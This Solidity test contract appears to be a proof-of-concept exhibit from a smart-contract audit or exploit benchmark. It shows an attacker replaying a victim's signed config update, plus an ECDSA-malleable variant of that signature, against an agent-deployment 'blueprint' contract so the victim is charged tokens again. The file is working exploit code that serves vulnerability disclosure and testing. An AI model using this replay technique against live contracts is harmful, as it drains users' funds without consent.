// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_420_L08_r1 is ExhibitHarness {
    address victim;
    address attacker = address(0xBAD);
    uint256 cost = 100e18;

    function _setup() private {
        victim = vm.addr(0xA11CE);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), cost);
        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // victim creates an agent (normal use)
        vm.startPrank(victim);
        bytes32 req = blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://server", address(mockToken)
        );
        vm.stopPrank();

        // worker picks it up
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, req);

        // victim signs and submits one config update (pays cost)
        string memory cfg = "config-v1";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, req, cfg, sig);

        uint256 balBefore = mockToken.balanceOf(victim);

        // attacker replays the victim's signature (exact bytes)
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, req, cfg, sig);

        // also try malleable variant (s -> n-s, v flipped) in case exact bytes were consumed
        uint256 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        bytes32 s2 = bytes32(n - uint256(s));
        uint8 v2 = v == 27 ? 28 : 27;
        bytes memory sigM = abi.encodePacked(r, s2, v2);
        vm.prank(attacker);
        try blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, req, cfg, sigM) {
            assertTrue(mockToken.balanceOf(victim) <= balBefore - 2 * cost, "no double charge");
        } catch {
            assertTrue(mockToken.balanceOf(victim) == balBefore - cost, "replay did not charge victim");
        }

        // harmful outcome: victim was charged again without acting
        assertTrue(mockToken.balanceOf(victim) < balBefore, "victim not charged by replay");
    }
}
